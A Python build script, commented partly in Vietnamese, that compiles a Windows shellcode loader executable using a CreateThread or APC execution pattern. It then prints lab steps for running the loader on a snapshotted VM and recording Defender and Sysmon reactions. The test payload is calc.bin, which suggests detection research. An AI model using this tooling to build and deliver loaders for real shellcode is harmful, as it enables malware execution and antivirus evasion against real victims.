"""
Build loader .exe vào output/loaders/ — persistent, không auto-delete.

Dùng để transfer sang VM test.

Usage:
    python scripts/build_loader_for_vm.py --phase 3c1 --shellcode tests/fixtures/calc.bin
    python scripts/build_loader_for_vm.py --phase 3c2 --shellcode tests/fixtures/calc.bin
    python scripts/build_loader_for_vm.py --phase 3c1 --shellcode tests/fixtures/calc.bin --run
"""

from __future__ import annotations

import argparse
import sys
import time
from datetime import datetime
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))

from src.m3_loader.builder import LoaderBuilder
from src.m3_loader.execute import generate_full_execute_source


def main() -> int:
    parser = argparse.ArgumentParser(description="Build loader for VM testing")
    parser.add_argument(
        "--phase", choices=["3c1", "3c2"], default="3c1",
        help="Execute pattern: 3c1 (CreateThread) or 3c2 (APC)",
    )
    parser.add_argument(
        "--shellcode", type=Path, required=True,
        help="Path to raw shellcode file (.bin)",
    )
    parser.add_argument(
        "--run", action="store_true",
        help="Run the loader after build (verify locally first)",
    )
    parser.add_argument(
        "--output-dir", type=Path, default=Path("output/loaders"),
        help="Output directory (default: output/loaders)",
    )
    args = parser.parse_args()

    # ─── Validate shellcode ─────────────────────────────────────
    if not args.shellcode.exists():
        print(f"[!] Shellcode not found: {args.shellcode}")
        return 1

    shellcode = args.shellcode.read_bytes()
    if not shellcode:
        print(f"[!] Shellcode file is empty: {args.shellcode}")
        return 1

    print(f"[+] Shellcode: {args.shellcode} ({len(shellcode)} bytes)")
    print(f"[+] Phase: {args.phase}")

    # ─── Build ──────────────────────────────────────────────────
    args.output_dir.mkdir(parents=True, exist_ok=True)

    # Timestamp để phân biệt các lần build
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    shellcode_name = args.shellcode.stem
    output_name = f"loader_{args.phase}_{shellcode_name}_{timestamp}.exe"

    source = generate_full_execute_source(shellcode, phase=args.phase)
    builder = LoaderBuilder()
    try:
        result = builder.build(
            template_source=source,
            placeholders={},
            output_dir=args.output_dir,
            output_name=output_name,
            cflags=["-O2", "-s"],
        )
    except Exception as e:
        print("\n[!!!] BUILD THAT BAI. LOI C TRINH BIEN DICH:")
        print(e)
        return 1

    print(f"\n[+] Build OK")
    print(f"    Binary:  {result.binary_path.absolute()}")
    print(f"    Source:  {result.source_path.absolute()}")
    print(f"    Size:    {result.size_bytes} bytes")
    print(f"    Build:   {result.build_time_ms:.0f}ms")
    print(f"    SHA256:  ", end="")

    import hashlib
    sha256 = hashlib.sha256(result.binary_path.read_bytes()).hexdigest()
    print(sha256)

    # ─── Optional run ───────────────────────────────────────────
    if args.run:
        print(f"\n[+] Running loader locally...")
        import subprocess
        start = time.perf_counter()
        proc = subprocess.run(
            [str(result.binary_path)],
            capture_output=True, text=True, timeout=30,
        )
        elapsed = (time.perf_counter() - start) * 1000
        print(f"    Exit:    {proc.returncode}")
        print(f"    Runtime: {elapsed:.0f}ms")
        print(f"    Stdout:  {proc.stdout.strip()}")
        if proc.stderr:
            print(f"    Stderr:  {proc.stderr.strip()}")

    # ─── Instructions ───────────────────────────────────────────
    print("\n" + "=" * 60)
    print("NEXT STEPS — Transfer to VM")
    print("=" * 60)
    print(f"""
1. Locate file:
   {result.binary_path.absolute()}

2. Transfer to Windows VM:
   Option A — Shared folder (VMware/VirtualBox):
     Copy to shared folder → access from VM
   Option B — SCP (if VM has SSH):
     scp "{result.binary_path}" user@192.168.56.20:C:/test/
   Option C — Drag & drop (VMware Tools required)

3. On VM — REVERT SNAPSHOT FIRST (critical!):
   - VMware: VM → Snapshot → Revert to "clean"
   - VirtualBox: Machine → Snapshots → Restore "clean"

4. Run on VM:
   - Navigate to folder with .exe
   - Double-click or: .\\{output_name}

5. Verify behavior:
   - Calculator opens?
   - Any Defender alert?
   - Sysmon log shows process creation?

6. After test — REVERT SNAPSHOT AGAIN (Defender may have learned signature)

7. Collect metrics:
   - Screenshot
   - Sysmon event log
   - Defender detection event (if any)
""")
    return 0


if __name__ == "__main__":
    sys.exit(main())